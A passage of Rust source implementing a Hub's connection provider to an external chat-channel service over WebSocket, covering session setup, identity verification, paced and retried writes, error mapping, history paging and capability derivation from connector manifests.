//! [`ExtWs`]: the Hub's side of one kind of connection to an external channel service. One object
//! is every view of the channel side: how a connection is made and verified
//! ([`ConnectionProvider`]), acting as you ([`ActAsUser`]), the media of its messages
//! ([`MediaFetch`]), history for an agent ([`HistoryRead`]) and people ([`ProfileAdapter`]). The
//! feed itself is [`super::ExtWsHook`].
//!
//! Every call goes over the connection's live session when its feed runs, or else over a session
//! opened for that call and closed after it.

use std::collections::{HashMap, HashSet};
use std::sync::atomic::{AtomicU32, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;
use steve_runtime::policy::{Backoff, Jitter, Retry};

use async_trait::async_trait;
use serde_json::{Value, json};
use steve_flow::AdapterError;
use steve_modules::accounts::connections::{
    AccountInfo, AuthKind, BlockScope, CapSpec, CapState, ConnCx, ConnectionProvider, FieldDef,
    FieldOut, Health, Integration, Owner, ProviderError, StartCx, area_of, cap_state,
};
use tokio::time::Instant;
use zeroize::Zeroizing;

use super::endpoint::{self, Endpoint};
use super::session::{CallError, OpenError, Session, Timing};
use super::wire::Identity;
use super::wire::{
    self, Handle, HandleKind, Reason, SessionStatus, WireMessage, WireSender, WritePolicy,
};
use super::{ADAPTER, BOT_ADAPTER, SYSTEM};
use crate::channel::{
    ActAsUser, ActTarget, ChannelAdapter, ChannelFeatures, HandleRef, InboundMessage, MemberInfo,
    Mention, MessageRef, OutContent, Profile, ProfileAdapter, ProfileAnswer, ProfileQuery,
    ReactionKind, SendKey, Sender, Sent, SpaceInfo, SpaceKind,
};
use crate::history::HistoryRead;
use crate::media::{MediaError, MediaFetch};

/// The credential form's keys: the URL and the pin go to `config`, the token to the vault.
pub const URL: &str = "url";
pub const TOKEN: &str = "token";
pub const PIN: &str = "pin";
/// `config` keys `verify` stores: the realm and your primary handle as the service gave them.
pub const REALM: &str = "realm";
pub const ME: &str = "me";
/// `connections.config` key: the platform the service said it reaches (hello `platform`, §16), a
/// provider id. Kept current on every connect; the 接入 page lists the connection under it.
pub const PLATFORM: &str = steve_modules::accounts::connections::PLATFORM_KEY;
/// `connections.config` key written by the Hub when connecting an installed plugin: the bounded
/// manifest plugin id used for metrics (never trusted from remote `hello` fields).
pub const PLUGIN_ID: &str = "plugin_id";
/// `connections.config` key recording whether the service's hello declared the full messaging
/// feature set (`wire::REQUIRED_FEATURES`), distinguishing messaging bridges from connector-only
/// plugins (such as `calendar.v1` sources).
pub const CHANNEL_MESSAGING: &str = "channel_messaging";
/// Optional copyable manual revocation command/hint declared by the plugin manifest.
pub const REVOKE_HINT: &str = "revoke_hint";
/// Recorded from `hello.features` on verify: whether the service exposes the `disconnect` RPC.
pub const SUPPORTS_REVOKE: &str = "supports_revoke";
/// Optional RPC feature name allowing a plugin to revoke upstream credentials on disconnect.
const FEATURE_DISCONNECT: &str = "disconnect";
/// Upper bound on trying to revoke upstream credentials during local disconnect.
const REVOKE_TIMEOUT: Duration = Duration::from_secs(5);
/// Maximum UTF-8 byte length accepted for a manual revocation hint.
const MAX_MANUAL_HINT_BYTES: usize = 256;
/// Last service-reported policy, for display only. Authorization always uses the live session.
const WRITE_POLICY: &str = "write_policy";
const WRITE_POLICY_AT: &str = "write_policy_checked_at";

/// How many times a read or a write is tried again (§2, §7).
const RETRIES: usize = 3;
/// Messages per history page and pages per gap and per chat (§5.5).
pub const GAP_PAGE: usize = 50;
pub const GAP_PAGES: usize = 10;

fn lock<T>(m: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|e| e.into_inner())
}

/// A token bucket pacing one connection's writes (§2).
struct Bucket {
    tokens: f64,
    at: Instant,
}

impl Bucket {
    fn take(&mut self, now: Instant, rate: f64, burst: f64) -> Option<Duration> {
        self.tokens = (self.tokens + now.duration_since(self.at).as_secs_f64() * rate).min(burst);
        self.at = now;
        if self.tokens >= 1.0 {
            self.tokens -= 1.0;
            None
        } else {
            Some(Duration::from_secs_f64((1.0 - self.tokens) / rate))
        }
    }
}

/// The live sessions of the feeds, by connection id, and each connection's write pacing.
#[derive(Default)]
pub(crate) struct Registry {
    live: Mutex<HashMap<String, Arc<Session>>>,
    buckets: Mutex<HashMap<String, Bucket>>,
}

/// The external channel connection (`ext_ws`).
pub struct ExtWs {
    identity: Identity,
    fields: Vec<FieldDef>,
    pub(crate) timing: Timing,
    pub(crate) reg: Registry,
}

impl Default for ExtWs {
    fn default() -> Self {
        Self::new()
    }
}

/// Who `me.get` says is signed in (§4.1).
#[derive(Debug, Clone, PartialEq)]
pub struct Me {
    pub identity: Identity,
    pub realm: String,
    pub primary: Handle,
    /// The name `me.get` gave, else the primary handle's value.
    pub display: String,
    /// `me.get` gave a name (`display` is not the handle's value).
    pub named: bool,
    pub aliases: Vec<Handle>,
}

impl ExtWs {
    pub fn new() -> Self {
        Self::with_timing(Timing::default())
    }

    pub fn bot() -> Self {
        Self::bot_with_timing(Timing::default())
    }

    pub fn bot_with_timing(timing: Timing) -> Self {
        Self {
            identity: Identity::Bot,
            ..Self::with_timing(timing)
        }
    }

    pub fn adapter(&self) -> &'static str {
        match self.identity {
            Identity::Self_ => ADAPTER,
            Identity::Bot => BOT_ADAPTER,
        }
    }

    fn require_identity(&self, identity: Identity) -> Result<(), ProviderError> {
        if self.identity == identity {
            Ok(())
        } else {
            Err(ProviderError::Auth(
                "channel service identity differs from the selected connection kind".into(),
            ))
        }
    }

    /// With other waits (tests).
    pub fn with_timing(timing: Timing) -> Self {
        Self {
            identity: Identity::Self_,
            fields: vec![
                FieldDef::plain(URL, "渠道服务地址")
                    .with_hint("wss://…；明文 ws:// 只允许 127.0.0.1 或 ::1"),
                FieldDef::secret(TOKEN, "访问令牌"),
                FieldDef::plain(PIN, "证书指纹")
                    .optional()
                    .with_hint("自签名证书时填 sha256:<64 位十六进制>"),
            ],
            timing,
            reg: Registry::default(),
        }
    }

    /// The feed's session of connection `conn` is this one from now on (`None`: it ended).
    pub(crate) fn set_live(&self, conn: &str, s: Option<Arc<Session>>) {
        let mut live = lock(&self.reg.live);
        match s {
            Some(s) => {
                live.insert(conn.to_string(), s);
            }
            None => {
                live.remove(conn);
            }
        }
    }

    fn live(&self, conn: &str) -> Option<Arc<Session>> {
        lock(&self.reg.live)
            .get(conn)
            .filter(|s| !s.is_closed())
            .cloned()
    }

    /// The endpoint and token of connection `cx`, checked again before every dial (§1).
    pub(crate) async fn endpoint(
        &self,
        cx: &ConnCx,
    ) -> Result<(Endpoint, Zeroizing<String>), ProviderError> {
        let url = cx.config_str(URL).unwrap_or_default();
        let ep = endpoint::check(url, cx.config_str(PIN))
            .map_err(|e| ProviderError::Rejected(e.message()))?;
        let token = cx.secret(TOKEN).await?;
        if !endpoint::token_ok(&token) {
            return Err(ProviderError::Rejected(endpoint::Refused::Token.message()));
        }
        Ok((ep, token))
    }

    /// Opens a session of connection `cx` and asks who is signed in.
    pub(crate) async fn open(
        &self,
        cx: &ConnCx,
    ) -> Result<
        (
            Arc<Session>,
            tokio::sync::mpsc::Receiver<super::session::Note>,
            Me,
        ),
        OpenFail,
    > {
        let (ep, token) = self.endpoint(cx).await.map_err(OpenFail::Provider)?;
        let now = cx.connections().modules().clock.now();
        let plugin = cx
            .config_str(PLUGIN_ID)
            .filter(|id| wire::valid_plugin_id(id))
            .unwrap_or_else(|| self.adapter());
        let (s, notes) = Session::open(&ep, &token, self.timing, now, plugin)
            .await
            .map_err(OpenFail::Open)?;
        drop(token);
        match me(&s).await {
            Ok(m) => {
                if let Err(e) = self.require_identity(m.identity) {
                    s.close(1000, "identity changed");
                    return Err(OpenFail::Provider(e));
                }
                Ok((s, notes, m))
            }
            Err(e) => {
                s.close(1000, "me.get failed");
                Err(OpenFail::Provider(call_err(e)))
            }
        }
    }

    /// A session to call on: the feed's, or one opened for this call (closed when the returned
    /// guard goes) whose identity is checked first.
    async fn session(&self, cx: &ConnCx) -> Result<Use, ProviderError> {
        if let Some(s) = self.live(cx.id()) {
            return Ok(Use { s, own: false });
        }
        let (s, _notes, me) = self.open(cx).await.map_err(OpenFail::into_provider)?;
        if let Err(e) = same_identity(cx.config(), &me) {
            s.close(1000, "account changed");
            return Err(e);
        }
        Self::remember_write_policy(cx, &s).await;
        Ok(Use { s, own: true })
    }

    /// Waits for the connection's next write slot (§2: `write_per_sec`, `write_burst`).
    async fn pace(&self, conn: &str, s: &Session) {
        let Some(rate) = s.limits().write_per_sec else {
            return;
        };
        let burst = f64::from(s.limits().write_burst.unwrap_or(1).max(1));
        loop {
            let wait = {
                let mut b = lock(&self.reg.buckets);
                let now = Instant::now();
                let e = b.entry(conn.to_string()).or_insert(Bucket {
                    tokens: burst,
                    at: now,
                });
                e.take(now, rate, burst)
            };
            let Some(wait) = wait else { return };
            tokio::time::sleep(wait).await;
        }
    }

    /// One write as you: paced, retried with the same idempotency key on `rate_limited` (after
    /// its hint plus up to 20 %) and on transient errors (§2, §4.4).
    async fn write(
        &self,
        cx: &ConnCx,
        method: &'static str,
        feature: &str,
        mut params: Value,
        key: Option<String>,
    ) -> Result<Value, ProviderError> {
        self.hub_writable(cx)?;
        let u = self.session(cx).await?;
        let s = &u.s;
        writable(s)?;
        let mut method = method;
        if !s.has(feature) {
            // a service that cannot reply in place still posts in the chat
            if method == "messages.reply" && s.has("messages.send") {
                method = "messages.send";
                if let Some(o) = params.as_object_mut() {
                    o.remove("to");
                    o.remove("in_thread");
                }
            } else {
                return Err(ProviderError::Unsupported);
            }
        }
        params["expected_sender"] = expected_sender(cx)?;
        params["expected_identity"] = self.identity.name().into();
        if let Some(k) = key {
            params["idempotency_key"] = k.into();
        }
        let policy = rpc_backoff(Duration::from_secs(1), Duration::from_secs(60));
        let calls = AtomicU32::new(0);
        let keyed = params.get("idempotency_key").is_some();
        policy
            .retry(
                || {
                    calls.fetch_add(1, Ordering::Relaxed);
                    let params = params.clone();
                    let (policy, calls) = (&policy, &calls);
                    async move {
                        self.pace(cx.id(), s).await;
                        // Recheck live authorization after every pace/backoff, including retries.
                        self.hub_writable(cx).map_err(|e| (e, Retry::Stop))?;
                        writable(s).map_err(|e| (e, Retry::Stop))?;
                        match s.call(method, params, s.timing().call).await {
                            Ok(v) => Ok(v),
                            Err(e) => {
                                let retry = rpc_retry(
                                    &policy,
                                    calls.load(Ordering::Relaxed) - 1,
                                    &e,
                                    Some(keyed),
                                );
                                if e.reason() == Some(Reason::WriteForbidden) {
                                    s.forbid_writes();
                                    Self::remember_write_policy(cx, s).await;
                                }
                                if let Some(Reason::AccountChanged | Reason::Unauthorized) =
                                    e.reason()
                                {
                                    s.close(1000, "account changed");
                                }
                                Err((write_err(e), retry))
                            }
                        }
                    }
                },
                |(_, retry)| *retry,
            )
            .await
            .map_err(|(e, _)| e)
    }

    /// All personal writes, including recall/reactions and direct connector dispatch, share the
    /// account's existing Hub switch. Re-read the row, including paused/revoked status, each time.
    /// A local denial must not be remembered as a provider-side write block.
    fn hub_writable(&self, cx: &ConnCx) -> Result<(), ProviderError> {
        if self.identity == Identity::Self_ {
            cx.connections()
                .cx_for(cx.ws(), cx.id(), Some(crate::spaces::SEND_AS_USER_CAP))
                .map_err(|e| ProviderError::Rejected(format!("Hub: {e}")))?;
        }
        Ok(())
    }

    pub(crate) async fn remember_write_policy(cx: &ConnCx, s: &Session) {
        let policy = Value::from(s.status().write_policy.name());
        let at = cx.connections().modules().clock.now();
        cx.connections()
            .update_config(cx.ws(), cx.id(), move |c| {
                if c.get(WRITE_POLICY) == Some(&policy) {
                    return false;
                }
                c[WRITE_POLICY] = policy;
                c[WRITE_POLICY_AT] = at.into();
                true
            })
            .await;
    }

    /// One read, retried up to 3 times on transient errors (§2).
    pub(crate) async fn read(
        s: &Session,
        method: &'static str,
        params: Value,
        timeout: Duration,
    ) -> Result<Value, CallError> {
        let policy = rpc_backoff(Duration::from_millis(500), Duration::from_secs(30));
        let calls = AtomicU32::new(0);
        policy
            .retry(
                || {
                    calls.fetch_add(1, Ordering::Relaxed);
                    let params = params.clone();
                    async move {
                        let result = s.call(method, params, timeout).await;
                        if result
                            .as_ref()
                            .is_err_and(|e| e.reason() == Some(Reason::Unsupported))
                        {
                            s.drop_feature(method);
                        }
                        result
                    }
                },
                |e| {
                    if s.is_closed() {
                        Retry::Stop
                    } else {
                        rpc_retry(&policy, calls.load(Ordering::Relaxed) - 1, e, None)
                    }
                },
            )
            .await
    }
}

/// Why opening a session for a connection failed.
#[derive(Debug)]
pub(crate) enum OpenFail {
    Provider(ProviderError),
    Open(OpenError),
}

impl OpenFail {
    pub(crate) fn into_provider(self) -> ProviderError {
        match self {
            Self::Provider(p) => p,
            Self::Open(o) => open_err(o),
        }
    }
}

/// An [`OpenError`] for the connection's health and the user.
pub(crate) fn open_err(e: OpenError) -> ProviderError {
    match e {
        OpenError::Auth(_) => ProviderError::Auth(steve_i18n::t!("channels.ext_ws.unauthorized")),
        OpenError::Refused(m) => ProviderError::Rejected(m),
        OpenError::Version(m) => {
            ProviderError::Rejected(steve_i18n::t!("channels.ext_ws.version", detail = m))
        }
        OpenError::Missing(m) => ProviderError::Rejected(steve_i18n::t!(
            "channels.ext_ws.missing_features",
            features = m.join(", ")
        )),
        OpenError::Transport(m) => {
            ProviderError::Transient(steve_i18n::t!("channels.ext_ws.unreachable", detail = m))
        }
    }
}

/// A [`CallError`] for the caller (§7's "What the Hub does").
pub(crate) fn call_err(e: CallError) -> ProviderError {
    match e {
        CallError::Rpc(r) => match r.reason {
            Reason::Unauthorized => {
                ProviderError::Auth(steve_i18n::t!("channels.ext_ws.unauthorized"))
            }
            Reason::AccountChanged => {
                ProviderError::Auth(steve_i18n::t!("channels.ext_ws.account_changed"))
            }
            Reason::Unsupported => ProviderError::Unsupported,
            Reason::SessionExpired => {
                ProviderError::Rejected(steve_i18n::t!("channels.ext_ws.session_expired"))
            }
            Reason::SessionLocked => {
                ProviderError::Rejected(steve_i18n::t!("channels.ext_ws.session_locked"))
            }
            Reason::WriteForbidden => ProviderError::Blocked(
                BlockScope::Connection,
                format!(
                    "{} [ext_ws write_forbidden (-32006)]",
                    steve_i18n::t!("channels.ext_ws.read_only")
                ),
            ),
            Reason::TargetForbidden => ProviderError::Blocked(
                BlockScope::Target,
                format!(
                    "{} [ext_ws target_forbidden (-32016)]",
                    steve_i18n::t!("channels.ext_ws.target_forbidden")
                ),
            ),
            Reason::Invalid
            | Reason::NotFound
            | Reason::Forbidden
            | Reason::TooLarge
            | Reason::IdempotencyConflict => ProviderError::Rejected(steve_i18n::t!(
                "channels.ext_ws.refused",
                detail = r.to_string()
            )),
            _ => ProviderError::Transient(steve_i18n::t!(
                "channels.ext_ws.unavailable",
                detail = r.to_string()
            )),
        },
        CallError::TooLarge => ProviderError::Rejected(steve_i18n::t!("channels.ext_ws.too_large")),
        e => ProviderError::Transient(steve_i18n::t!(
            "channels.ext_ws.unavailable",
            detail = e.to_string()
        )),
    }
}

/// A [`CallError`] of a write: as [`call_err`], except that `forbidden` on a write is the
/// credential's missing write permission, which every later write meets too (§7).
pub(crate) fn write_err(e: CallError) -> ProviderError {
    match &e {
        CallError::Rpc(r) if r.reason == Reason::Forbidden => ProviderError::Blocked(
            BlockScope::Connection,
            steve_i18n::t!("channels.ext_ws.refused", detail = r.to_string()),
        ),
        _ => call_err(e),
    }
}

/// A session borrowed for one call; one opened for it is closed after.
struct Use {
    s: Arc<Session>,
    own: bool,
}

impl Drop for Use {
    fn drop(&mut self) {
        if self.own {
            self.s.close(1000, "done");
        }
    }
}

fn rpc_backoff(base: Duration, max: Duration) -> Backoff {
    Backoff {
        base,
        max,
        factor: 2,
        jitter: Jitter::None,
        attempts: Some(RETRIES as u32),
        reset_after: None,
    }
}

// `write`: None for reads, Some(keyed) for writes. Keep timeout safety and the protocol's
// inclusive millisecond jitter while Backoff owns attempts, exponential caps and sleeping.
fn rpc_retry(policy: &Backoff, attempt: u32, error: &CallError, write: Option<bool>) -> Retry {
    match (error, error.reason()) {
        (CallError::Rpc(r), Some(Reason::RateLimited)) => {
            let delay = if let Some(ms) = r.retry_after_ms() {
                Duration::from_millis(ms)
                    + Jitter::Full.milliseconds(Duration::from_millis(ms / 5), &mut rand::rng())
            } else {
                Jitter::Full.milliseconds(policy.delay(attempt, &mut rand::rng()), &mut rand::rng())
            };
            Retry::After(delay)
        }
        (_, Some(Reason::Internal | Reason::UpstreamUnavailable | Reason::Timeout)) => {
            Retry::After(
                Jitter::Full
                    .milliseconds(policy.delay(attempt, &mut rand::rng()), &mut rand::rng()),
            )
        }
        (CallError::Timeout, None) => match write {
            None => Retry::Now,
            Some(true) => Retry::After(
                Jitter::Full
                    .milliseconds(policy.delay(attempt, &mut rand::rng()), &mut rand::rng()),
            ),
            Some(false) => Retry::Stop,
        },
        _ => Retry::Stop,
    }
}

/// Writes may go out: not read-only, the remote session usable (§3.6, §9.2).
fn writable(s: &Session) -> Result<(), ProviderError> {
    let st = s.status();
    if st.write_policy == WritePolicy::Forbidden {
        return Err(ProviderError::Blocked(
            BlockScope::Connection,
            format!(
                "{} [ext_ws session.write_policy=forbidden]",
                steve_i18n::t!("channels.ext_ws.read_only")
            ),
        ));
    }
    match st.status {
        SessionStatus::Ok => Ok(()),
        SessionStatus::Expired => Err(ProviderError::Rejected(steve_i18n::t!(
            "channels.ext_ws.session_expired"
        ))),
        SessionStatus::Locked => Err(ProviderError::Rejected(steve_i18n::t!(
            "channels.ext_ws.session_locked"
        ))),
    }
}

/// `me.get`, checked (§4.1).
pub(crate) async fn me(s: &Session) -> Result<Me, CallError> {
    let v = ExtWs::read(s, "me.get", json!({}), s.timing().call).await?;
    let bad = |m: &str| CallError::Rpc(wire::RpcError::new(Reason::Invalid, m));
    let realm = v
        .get("realm")
        .and_then(Value::as_str)
        .unwrap_or(&s.hello().realm)
        .to_string();
    if realm != s.hello().realm {
        return Err(bad("me.get names another realm than hello"));
    }
    let user = v.get("user").ok_or_else(|| bad("me.get without a user"))?;
    let primary = Handle::parse(user.get("id").unwrap_or(&Value::Null)).map_err(|e| bad(&e))?;
    if primary.kind == HandleKind::Platform {
        return Err(bad("a platform handle is never a primary handle"));
    }
    let identity = Identity::parse(v.get("identity")).map_err(|e| bad(&e))?;
    if identity != s.hello().identity {
        return Err(bad("me.get identity differs from hello"));
    }
    let display = wire::text_field(user, "display", 256);
    Ok(Me {
        identity,
        realm,
        named: display.is_some(),
        display: display.unwrap_or_else(|| primary.value.clone()),
        aliases: wire::aliases(user),
        primary,
    })
}

/// The connection's account handle for `me` (in [`SYSTEM`]).
fn account_handle(me: &Me) -> String {
    format!(
        "{}:{}:{}",
        me.realm,
        me.primary.kind.name(),
        me.primary.value
    )
}

/// The identity is the one the connection was made with (§4.1, §5.7): else `account_changed`.
pub(crate) fn same_identity(config: &Value, me: &Me) -> Result<(), ProviderError> {
    let realm = config.get(REALM).and_then(Value::as_str);
    let stored = config.get(ME).and_then(|m| Handle::parse(m).ok());
    let identity = Identity::parse(config.get("identity")).ok();
    let same = identity == Some(me.identity)
        && realm.is_none_or(|r| r == me.realm)
        && stored.is_none_or(|h| h == me.primary);
    if same {
        Ok(())
    } else {
        Err(ProviderError::Auth(steve_i18n::t!(
            "channels.ext_ws.account_changed"
        )))
    }
}

/// `expected_sender` of every write (§4.4): the primary handle `me.get` gave at connect time.
fn expected_sender(cx: &ConnCx) -> Result<Value, ProviderError> {
    cx.config()
        .get(ME)
        .and_then(|m| Handle::parse(m).ok())
        .map(|h| h.to_value())
        .ok_or_else(|| ProviderError::Auth(steve_i18n::t!("channels.ext_ws.account_changed")))
}

/// `{source_id?, id?}` of a stored message (§4.4).
fn target(msg: &MessageRef) -> Result<Value, ProviderError> {
    let mut t = json!({});
    if let Some(s) = msg.source_id.as_deref().filter(|s| !s.is_empty()) {
        t["source_id"] = s.into();
    }
    if let Some(i) = msg.id() {
        t["id"] = i.into();
    }
    if t.as_object().is_some_and(|o| o.is_empty()) {
        return Err(ProviderError::Rejected(steve_i18n::t!(
            "channels.ext_ws.no_target"
        )));
    }
    Ok(t)
}

/// The handle systems the Hub knows in workspace `ws` (a `platform` alias of another system is
/// dropped, §6).
pub(crate) fn known_systems(cx: &ConnCx) -> HashSet<String> {
    cx.connections()
        .modules()
        .store
        .read(|r| steve_store::Systems(r).list(cx.ws()))
        .map(|v| v.into_iter().map(|s| s.id).collect())
        .unwrap_or_default()
}

/// One handle in the Hub (`None`: a platform handle of a system the Hub does not know).
fn hub_ref(h: &Handle, realm: &str, known: &HashSet<String>) -> Option<HandleRef> {
    let (system, handle) = h.hub(realm);
    if h.kind == HandleKind::Platform && !known.contains(&system) {
        return None;
    }
    Some(HandleRef::new(system, handle))
}

pub(crate) fn sender(s: &WireSender, realm: &str, known: &HashSet<String>) -> Sender {
    let primary = hub_ref(&s.id, realm, known).unwrap_or_else(|| {
        let (sys, h) = s.id.hub(realm);
        HandleRef::new(sys, h)
    });
    let mut out = Sender::new(primary).bot(s.is_bot).external(s.external);
    if let Some(d) = &s.display {
        out = out.display_name(d.clone());
    }
    for a in &s.aliases {
        if let Some(h) = hub_ref(a, realm, known) {
            out = out.alias(h);
        }
    }
    out
}

/// A wire message as the Hub takes it in (§6). `via`: `ws` or `history`.
pub(crate) fn inbound(
    m: &WireMessage,
    realm: &str,
    known: &HashSet<String>,
    via: &str,
) -> InboundMessage {
    let mut msg = InboundMessage::without_id(
        m.chat_id.clone(),
        sender(&m.sender, realm, known),
        m.text.clone(),
        m.created_ms,
    )
    .source_id(m.source_id.clone())
    .mine(m.is_mine);
    msg.external_id = m.id.clone().unwrap_or_default();
    msg.event_id = Some(m.source_id.clone());
    msg.space_kind = m.chat_kind;
    msg.space_name = m.chat_name.clone();
    msg.thread_key = m.thread_id.clone();
    msg.reply_to = m.reply_to.clone();
    msg.root_id = m.root_id.clone();
    msg.mentions = m
        .mentions
        .iter()
        .map(|x| Mention {
            handle: x.user.as_ref().and_then(|u| hub_ref(u, realm, known)),
            name: x.name.clone(),
            is_connection: x.is_me,
        })
        .collect();
    msg.attachments = m.attachments.clone();
    msg.via = Some(via.into());
    msg.raw = m.raw.clone();
    msg.edited = m.edited_ms;
    if let Some((text, card)) = body_from_raw(&m.text, &m.raw) {
        msg.text = text;
        msg.attachments.extend(card);
    }
    msg
}

/// A text the remote could not render (empty, or a bracketed placeholder such as
/// `[unsupported message]`) read again from `raw` via registered platform syntax hooks (§6):
/// rich text and cards keep their words. Only a card's read-only `card` attachment comes along:
/// media keys in `raw` are the platform's, not this protocol's (§8).
fn body_from_raw(text: &str, raw: &Value) -> Option<(String, Vec<Value>)> {
    let t = text.trim();
    let placeholder = t.is_empty()
        || (t.starts_with('[') && t.ends_with(']') && t.chars().count() <= 40 && !t.contains('\n'));
    if !placeholder {
        return None;
    }
    let (body, atts) = crate::syntax::reparse_raw(raw)?;
    if body.trim().is_empty() {
        return None;
    }
    Some((
        body,
        atts.into_iter().filter(|a| a["type"] == "card").collect(),
    ))
}

/// One page of `messages.history` (§4.3): checked messages, the next page token, whether the
/// remote saw the whole range. A malformed message is dropped and logged.
pub(crate) async fn history_page(
    s: &Session,
    chat: &str,
    from_ms: i64,
    to_ms: i64,
    limit: usize,
    page: Option<&str>,
    now: i64,
) -> Result<(Vec<WireMessage>, Option<String>, bool), CallError> {
    let mut params = json!({"chat_id": chat, "from_ms": from_ms, "to_ms": to_ms,
        "limit": limit.clamp(1, s.limits().history_max_limit), "order": "asc"});
    if let Some(p) = page {
        params["page_token"] = p.into();
    }
    let v = ExtWs::read(s, "messages.history", params, s.timing().history).await?;
    let max_text = s.limits().max_text_bytes;
    let msgs = v
        .get("messages")
        .and_then(Value::as_array)
        .map(|a| {
            a.iter()
                .filter_map(|m| match WireMessage::parse(m, now, max_text) {
                    Ok(m)
                        if m.chat_id == chat && m.created_ms >= from_ms && m.created_ms < to_ms =>
                    {
                        Some(m)
                    }
                    Ok(_) => None,
                    Err(e) => {
                        tracing::warn!("ext_ws: a history message dropped: {e}");
                        None
                    }
                })
                .collect()
        })
        .unwrap_or_default();
    let next = v
        .get("next_page_token")
        .and_then(Value::as_str)
        .filter(|t| wire::opaque_ok(t, 1024))
        .map(str::to_string);
    let complete = v.get("complete").and_then(Value::as_bool).unwrap_or(true);
    Ok((msgs, next, complete))
}

/// Reads `[from_ms, to_ms)` of `chat`, oldest first: at most `max` messages and `pages` pages,
/// each range at most 31 days. `bool`: everything in the range was read.
#[allow(clippy::too_many_arguments)]
pub(crate) async fn read_range(
    s: &Session,
    chat: &str,
    from_ms: i64,
    to_ms: i64,
    max: usize,
    page_limit: usize,
    pages: usize,
    now: i64,
) -> Result<(Vec<WireMessage>, bool), CallError> {
    let mut out: Vec<WireMessage> = Vec::new();
    let mut complete = true;
    let mut start = from_ms;
    let mut used = 0;
    while start < to_ms {
        let end = (start + wire::MAX_HISTORY_RANGE_MS).min(to_ms);
        let mut token: Option<String> = None;
        loop {
            if used >= pages || out.len() >= max {
                return Ok((out, false));
            }
            used += 1;
            let want = page_limit.min(max - out.len());
            let (msgs, next, whole) =
                history_page(s, chat, start, end, want, token.as_deref(), now).await?;
            complete &= whole;
            out.extend(msgs);
            match next {
                Some(t) if Some(&t) != token.as_ref() => token = Some(t),
                _ => break,
            }
        }
        start = end;
    }
    Ok((out, complete))
}

/// Whether a service's hello advertises all required messaging features (`REQUIRED_FEATURES`).
/// Connector-only plugins only need `["me", "changes"]` and return `false`.
pub(crate) fn hello_has_messaging(hello: &wire::Hello) -> bool {
    wire::REQUIRED_FEATURES
        .iter()
        .all(|f| hello.features.contains(*f))
}

fn resource_area(resource: &str) -> Option<&'static str> {
    match resource.to_ascii_lowercase().as_str() {
        "document" | "doc" | "docs" | "wiki" | "drive" | "file" | "knowledge" => Some("docs"),
        "sheet" | "sheets" | "spreadsheet" | "bitable" | "base" => Some("sheets"),
        "calendar" | "event" | "events" => Some("calendar"),
        "task" | "tasks" | "issue" | "issues" | "todo" => Some("tasks"),
        "approval" | "approvals" => Some("approval"),
        "minutes" | "meeting" | "meetings" | "okr" => Some("minutes"),
        "mail" | "email" | "mailbox" => Some("mail"),
        "contact" | "contacts" | "directory" | "user" | "department" | "org" => Some("directory"),
        "repo" | "repository" | "pull_request" => Some("repo"),
        "chat" | "message" | "channel" => Some("channel"),
        _ => None,
    }
}

fn connector_cap_specs(manifest: &crate::connector::Manifest, identity: Identity) -> Vec<CapSpec> {
    let mut specs: Vec<CapSpec> = Vec::new();
    let mut push_cap = |area: &str, cap: &str| {
        if let Some(existing) = specs.iter_mut().find(|s| s.area == area) {
            if !existing.caps.iter().any(|c| c == cap) {
                existing.caps.push(cap.to_string());
            }
        } else {
            specs.push(CapSpec::supported(area, &[cap]));
        }
    };
    for profile in &manifest.profiles {
        if profile.id == "calendar.v1" {
            let caps: Vec<&str> = if profile.caps.is_empty() {
                vec!["cal.read"]
            } else {
                profile.caps.iter().map(String::as_str).collect()
            };
            for cap in caps {
                push_cap("calendar", cap);
            }
            continue;
        }
        for cap in &profile.caps {
            if let Some(area) = area_of(cap) {
                push_cap(area, cap);
            }
        }
    }
    for op in &manifest.operations {
        if identity == Identity::Bot && op.as_you() {
            continue;
        }
        let Some(resources) = op.annotations["steve"]["resources"].as_array() else {
            continue;
        };
        let suffix = if op.read_only() { "read" } else { "write" };
        for r in resources.iter().filter_map(Value::as_str) {
            if let Some(area) = resource_area(r) {
                let cap = format!("{area}.{suffix}");
                push_cap(area, &cap);
            }
        }
    }
    specs
}

fn ext_ws_has_messaging(config: &Value, derived: &[CapSpec]) -> bool {
    let has_non_channel = derived.iter().any(|c| c.area != "channel");
    match config.get(CHANNEL_MESSAGING).and_then(Value::as_bool) {
        Some(v) => v,
        None => !has_non_channel,
    }
}

impl ExtWs {
    /// Runtime write capability code gating non-read-only connector operations
    /// (mirrors `connector::connector_tools`).
    fn write_gate_cap(&self) -> &'static str {
        match self.identity {
            Identity::Self_ => "msg.send_as_user",
            Identity::Bot => "msg.send",
        }
    }
}

#[async_trait]
impl ConnectionProvider for ExtWs {
    fn id(&self) -> &str {
        self.adapter()
    }

    fn system(&self) -> &str {
        SYSTEM
    }

    fn name(&self) -> &str {
        match self.identity {
            Identity::Self_ => "其他聊天工具",
            Identity::Bot => "其他聊天工具（机器人）",
        }
    }

    fn display_name(&self) -> String {
        match self.identity {
            Identity::Self_ => steve_i18n::t!("channels.text.ext_ws_name"),
            Identity::Bot => self.name().to_owned(),
        }
    }

    fn caps(&self) -> &[&'static str] {
        match self.identity {
            Identity::Self_ => &["msg.receive", "msg.send_as_user"],
            Identity::Bot => &["msg.receive", "msg.send"],
        }
    }

    fn available_caps_for(&self, granted_scopes: &[String], config: &Value) -> Vec<String> {
        let Some(manifest) = config
            .get("connector")
            .filter(|v| !v.is_null())
            .and_then(|v| crate::connector::Manifest::parse(v).ok())
        else {
            return self.available_caps(granted_scopes);
        };
        let derived = connector_cap_specs(&manifest, self.identity);
        let messaging = ext_ws_has_messaging(config, &derived);
        let has_write_op = manifest
            .operations
            .iter()
            .any(|op| !op.read_only() && !(self.identity == Identity::Bot && op.as_you()));
        // Every `ext_ws` connection speaks the `me` + `changes` protocol whose long-connection
        // lifecycle (`ext_ws::decl().receive_cap`) is gated on `msg.receive`. Always retain
        // `msg.receive` so connector-only services keep their `changes` feed live and callers
        // can disable write capabilities via `PATCH {"caps": ["msg.receive"]}`.
        let mut out = if messaging {
            self.available_caps(granted_scopes)
        } else if has_write_op {
            vec!["msg.receive".to_string(), self.write_gate_cap().to_string()]
        } else {
            vec!["msg.receive".to_string()]
        };
        for spec in &derived {
            for cap in &spec.caps {
                if steve_modules::accounts::connections::CAPS.contains(&cap.as_str())
                    && !out.iter().any(|existing| existing == cap)
                {
                    out.push(cap.clone());
                }
            }
        }
        out
    }

